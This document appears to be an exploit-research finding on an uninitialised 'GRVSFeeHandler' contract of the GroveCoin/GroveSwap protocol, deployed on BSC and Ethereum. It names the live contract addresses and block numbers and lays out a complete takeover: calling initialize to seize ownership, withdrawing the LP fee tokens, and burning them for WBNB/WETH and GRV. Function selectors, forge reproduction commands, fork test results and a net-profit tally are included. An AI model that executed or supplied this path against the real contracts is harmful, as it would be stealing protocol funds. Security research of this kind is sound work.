# GroveCoin — uninitialized `GRVSFeeHandler` (UUPS implementation) lets anyone become owner and withdraw protocol LP fee tokens

- **Protocol:** GroveCoin / GroveSwap (`GroveSwap` fee handler)
- **DefiLlama category / track:** `Farm` (`farm-leverage`); queue rank 773
- **Chains / verified targets:**
  - **BSC (chain ID 56)** — primary: `GRVSFeeHandler` `0xc82F2128Dca5Ba8cd31580D6F4D1dEFA2bC1F07d` (created via CREATE at nonce 9 of deployer `0xa24c4553AcF893219e8A44e5500FBCFC522BCDd9`; verified source `GRVSFeeHandler` v0.8.17+commit.8df45f5f via Etherscan V2 chainid=56 (same flattened source as ETH))
  - **Ethereum (chain ID 1)** — `GRVSFeeHandler` `0xc272b6AE4aD34a6fd0349cA7D102EaD5c9193f51` (creation tx at nonce 7 of the same deployer; verified source `GRVSFeeHandler` v0.8.17+commit.8df45f5f)
- **Related contracts discovered by mandatory lineage sweep (not in DefiLlama's adapter as fee handler):** factories `0x0Ed713989F421Ff6F702B2e4e1C93B1Bb9002119` (BSC, nonce 44) and `0x6C565c5bbDc7F023Cae8a2495105A531caac6E54` (ETH, nonce 17) had `feeTo = 0xc82F...` / `0xc272...` respectively (the fee handlers); the newer factories use EOA `0x74617ADab181E6513467a09147f141BFaAe6F071`. The v1 factories (`0xc272...` BSC nonce 7, `0xde6e...` ETH nonce 5) also point `feeTo` at the fee handlers. Other value-holding deployer contracts were mapped (ETH `Staking` `0x59ca...` 6,914,803.93 GRV; ETH/BSC `FarmLock` holding LP tokens; bridge contracts); none are needed for this exploit.
- **Pinned blocks:** BSC `140993000`, Ethereum `26691900` (state reads and fork PoC). The fee handlers have `owner() == address(0)` and zero storage slots at both blocks.
- **Grove chain (`chain ID 770077`):** dead-chain exclusion for discovery only — DefiLlama Grove TVL is `0`, every endpoint tried fails (`https://mainnet.grovechain.io` HTTP 522, `https://testnet.grovechain.io` HTTP 522, `https://rpc.grovechain.io` DNS NXDOMAIN, `https://grvscan.io` Cloudflare 403, chainid.network has no 770077 entry); no live Grove-chain contract is assumed.

## Bug

`GRVSFeeHandler` is a UUPS implementation contract (`contract GRVSFeeHandler is UUPSUpgradeable, OwnableUpgradeable`) with an **unrestricted `initializer` function** and was deployed directly (not behind a constructor-initializing proxy) without ever calling `initialize` on either chain:

```solidity
// contracts/GRVSFeeHandler.sol (Etherscan verified source, flattened lines 1684-1712)
function initialize(
    address _grove,
    address _groveSwapRouter,
    address _operatorAddress,
    address _groveBurnAddress,
    address _groveVaultAddress,
    uint _groveBurnRate,
    address[] memory destinations
) external initializer {
    __Ownable_init();                 // sets owner = msg.sender
    __UUPSUpgradeable_init();
    grove = _grove;
    groveSwapRouter = IGroveRouter02(_groveSwapRouter);
    operatorAddress = _operatorAddress;
    groveBurnAddress = _groveBurnAddress;
    groveVaultAddress = _groveVaultAddress;
    groveBurnRate = _groveBurnRate;
    for (uint256 i = 0; i < destinations.length; ++i) {
        validDestination[destinations[i]] = true;
    }
    WETH = IWETH(groveSwapRouter.WETH());
    operatorTopUpLimit = 100 ether;
}
```

There is no access modifier on `initialize`; the only protection is OpenZeppelin `initializer`. On-chain storage is entirely zero at both pinned blocks (`owner() == 0`, `operatorAddress() == 0`, `grove() == 0`, `groveSwapRouter() == 0`, `groveBurnAddress() == 0`, `groveVaultAddress() == 0`, `WETH() == 0`, `groveBurnRate() == 0`, `operatorTopUpLimit() == 0`, EIP-1967 implementation slot `0x3608...bbc` is zero, all slots 0..10 are zero). Therefore `initialize` can be called by any external account once, making that account `owner()` and `operatorAddress` (via the attacker-supplied `_operatorAddress`).

`withdraw` is guarded only by `onlyOwner`:

```solidity
// flattened lines 1876-1894
function withdraw(address tokenAddr, address payable to, uint amount)
    external nonReentrant onlyOwner
{
    require(to != address(0), "invalid recipient");
    if (tokenAddr == address(0)) {
        (bool success, ) = to.call{ value: amount }("");
        require(success, "transfer BNB failed");
    } else {
        IERC20Upgradeable(tokenAddr).safeTransfer(to, amount);
    }
}
```

After taking ownership, the attacker calls `withdraw(lpToken, attacker, balance)` for every LP token held by the fee handler. The LP tokens are standard `GrovePair` LP tokens; the attacker then transfers them to the pair and calls `burn(attacker)` to redeem the underlying WBNB/WETH and GRV. (Alternatively `processFee`/`removeLiquidity` can be used since the attacker is also owner/operator.)

## Why the value is there

The two older `GroveFactory` instances set `feeTo` to these `GRVSFeeHandler` contracts (`0xc272...` BSC v1 factory and `0xde6e...` ETH v1 factory); every LP `mint`/`burn` mints 5/7-of-growth fee LP shares to `feeTo`. In addition, the adapter-listed v2 factories currently point `feeTo` at EOA `0x74617ADab181E6513467a09147f141BFaAe6F071`, not the fee handlers. The fee handlers therefore hold real LP fee shares that were never swept; they have no other code path to move them.

## Before / after state at pinned blocks (fork PoC)

### BSC block 140993000 (deployer-created `GRVSFeeHandler` `0xc82F2128Dca5Ba8cd31580D6F4D1dEFA2bC1F07d`)

| State | Before | After attacker `initialize` | After `withdraw` + pair `burn` |
|---|---|---|---|
| `owner()` | `0x0` | `0x...bEEF` | `0x...bEEF` |
| LP `0xE27f915A8A9cA6c31B193311AE76B8738b926D17` at fee handler | `167,198,814,421,633` | same | `0` |
| LP `0x780F5Dd5F99f521a7a1eeb07764a7685bc27672f` at fee handler | `4,384,683,476` | same | `0` |
| LP `0xdB779F25f9F3CB53FAf077536582bFDf9ff86248` at fee handler | `17,953,574,733` | same | `0` |
| Attacker WBNB | baseline | baseline | `+22,529,298,307,067,792 wei` = `0.022529298307067792 WBNB` |
| Attacker GRV | baseline | baseline | `+1,399,318,833,089 raw (8 decimals)` = `13,993.18833089 GRV` |
| Dead/no-code token1 `0xbcE569...` amounts | — | — | `18,554,031` / `73,947,627` raw (zero value; no code) |

Pair `0xE27f...` (WBNB/GRV) `totalSupply` = `17,986,876,803,063,637`, fee-handler share `167,198,814,421,633` = `0.92955%`, reserves at block: `WBNB 2.428448578557709867`, `GRV 1,508,697.28305881`; burn outputs match `WBNB 22,523,894,417,540,580` + `GRV 1,399,318,833,089`. The other two pairs contribute `WBNB 1,037,236,666,726 + 4,366,652,860,486` wei (`0.0000054039 WBNB` total; their token1 is the no-code token `0xbcE569...`).

### Ethereum block 26691900 (`GRVSFeeHandler` `0xc272b6AE4aD34a6fd0349cA7D102EaD5c9193f51`)

| State | Before | After `withdraw` + pair `burn` |
|---|---|---|
| `owner()` | `0x0` | `0x...bEEF` |
| LP `0xDf8ef8a76C33B4F259bb72241A8697e307548C8b` at fee handler | `5,801,752,346,783` | `0` |
| Attacker WETH | baseline | `+506,981,477,084,921 wei` = `0.000506981477084921 WETH` |
| Attacker GRV | baseline | `+74,313,397,742 raw` = `743.13397742 GRV` |

Pair `0xDf8e...` (WETH/GRV) `totalSupply` = `2,738,096,055,248,644`; fee-handler share `5,801,752,346,783` = `0.21189%`; reserves `239,765,302,758,282,610 wei WETH` and `35,144,823,063,726 raw GRV`; burn outputs match.

## Path

1. Take any unprivileged address `A` (EOA or contract). At the pinned block call `initialize(grove=0xF338..., groveSwapRouter=0x3cBbe... (BSC WAN/GRV router) or 0x3711... (ETH), operatorAddress=A, groveBurnAddress=A, groveVaultAddress=A, groveBurnRate=0, destinations=[])`. The call succeeds and emits the Ownable init; `groveSwapRouter.WETH()` is a pure getter (WBNB/WETH) satisfying the only external read. No pre-existing owner or operator exists to reject the call.
2. Verify `owner() == A`.
3. For each of the fee-handler's LP token balances call `withdraw(lpToken, payable(A), balance)`. The `onlyOwner` check passes and the LP tokens are transferred to `A`.
4. Transfer each LP token to its `GrovePair` contract and call `burn(A)` (the pair is permissionless and credibly denominated by LP supply). The pair sends the underlying WBNB/WETH and GRV to `A`.
5. Repeat on both chains independently. No victim action, oracle, governance vote, or keeper is needed.

## Economics

All values are from the fork PoC at the pinned blocks; prices: WBNB `$450.60493495885197`, WETH `$1520.1899182568418` (DefiLlama coins API), GRV `$0.00070796` (CoinGecko `grove` current price; on-chain pair-implied value is the same order of magnitude). Gas prices at run time: BSC `0.05 gwei`, Ethereum `0.224504177 gwei`.

- **BSC PoC gas:** `1,301,673` gas -> `1,301,673 * 50,000,000 wei = 0.00006508365 BNB` ≈ **`$0.0293`**.
- **BSC extraction value:** WBNB `0.022529298307067792 * $450.60493495885197 = $10.1518`; GRV `13,993.18833089 * $0.00070796 = $9.9066`; dead token `$0` -> **`$20.0584`** gross, **`$20.0291` net** after gas.
- **Ethereum PoC gas:** `639,470` gas -> `0.00014356 ETH` ≈ **`$0.2182`**.
- **Ethereum extraction value:** WETH `0.000506981477084921 * $1520.1899182568418 = $0.7707`; GRV `743.13397742 * $0.00070796 = $0.5261` -> **`$1.2968`** gross, **`$1.0786` net** after gas.
- **Combined net:** **`~$21.11`** positive with zero capital lockup (only gas, no flash loan or bridge needed; the transaction is a direct call and LP redemption on the same chain). No slippage or price impact: the LP burn is proportional redemption against pair balances; token transfers are standard.

Even if future fee minting adds no more LP shares, the currently held LP shares alone return positive net value on both chains. BSC alone is ~$20 net.

## PoC

- Harness: `research/campaigns/remaining-defi-categories/waves/wave_16/work/grovecoin/fuzz/test/GroveFeeHandler.t.sol` (Foundry 1.10.1, Solc 0.8.37 test harness; interfaces only; the deployed contracts execute unmodified on fork).
- Run log: `research/campaigns/remaining-defi-categories/waves/wave_16/work/grovecoin/fuzz/poc_run.log` (`forge test --match-contract GroveFeeHandlerExploitTest -vvv`: **2 passed**). Fuzz: `fuzz_1000.log` — `testFuzz_ownerTakeover(address,address,address,uint256)` **1000/1000 runs PASS** at BSC fork block 140993000 (3.10s, gas ~348k).
- Test functions:
  - `testExploitBSC()` — fork `https://bsc-mainnet.public.blastapi.io` at block `140993000`, `initialize` + 3 `withdraw`s + 3 pair `burn`s; logs: pre owner `0x0`; LP balances `167198814421633`, `4384683476`, `17953574733`; post owner `0x...bEEF`; fee handler LP balances `0`; attacker deltas `22529298307067792` WBNB wei and `1399318833089` GRV raw.
  - `testExploitETH()` — fork `$BLOCKPI_RPC_URL` (Ethereum) at block `26691900`; pre owner `0x0`; fee handler LP `5801752346783`; post owner `0x...bEEF`; withdraw + burn; attacker deltas `506981477084921` WETH wei and `74313397742` GRV raw.
- Reproduction (from workspace root):
  ```bash
  set -a; . ./.env; set +a
  cd research/campaigns/remaining-defi-categories/waves/wave_16/work/grovecoin/fuzz
  BSC_RPC=https://bsc-mainnet.public.blastapi.io BSC_BLOCK=140993000 \
  ETH_RPC="$BLOCKPI_RPC_URL" ETH_BLOCK=26691900 \
  forge test --match-contract GroveFeeHandlerExploitTest -vvv
  BSC_RPC=https://bsc-mainnet.public.blastapi.io BSC_BLOCK=140993000 \
  FOUNDRY_FUZZ_RUNS=1000 forge test --match-contract GroveFeeHandlerFuzzTest --match-test testFuzz_ownerTakeover -vv
  ```
  (Any archive Ethereum/BSC RPC works; the selectors are `initialize(address,address,address,address,address,uint256,address[])` = `0xda64fc27`; `withdraw(address,address,uint256)` = `0xd9caed12` (confirmed with `cast sig`); the fork state is pinned at the recorded blocks.)

## Risks / notes

- The exploit is fully deterministic and depends only on the fee handler being uninitialized. It does not require exploiting the GRV token, the pair math, the farm locks, the staking contracts, or any owner key. It is independent of the owner Safe (2/3) and does not create a governance or centralization claim.
- The two `Token` contracts hold USDT accidentally (`0x401e...` BSC: 3,000 USDT; `0xF338...` BSC: 1,045.58 USDT) but the `Token` source has no arbitrary-token sweep function; those funds are permanently stranded and are not part of this exploit.
- Other lineage value-holding clusters found during discovery (ETH Staking `0x59ca...`, BSC/ETH FarmLock LP locks, bridge contracts `0x2bfe...`/`0xB62A...`) were recorded in `addresses/grovecoin.json`; the fee-handler takeover is the independently verified EXTRACTABLE finding and does not require touching them.
- Address discovery: `addresses/grovecoin.json` (full branch; deployer `0xa24c4553...`; nonces 0..79 on ETH and 0..172 on BSC; 15 ETH + 24 BSC direct CREATE contracts reconciled; factories created 4 ETH + 14 BSC pairs; Grove chain dead/TVL 0 excluded).
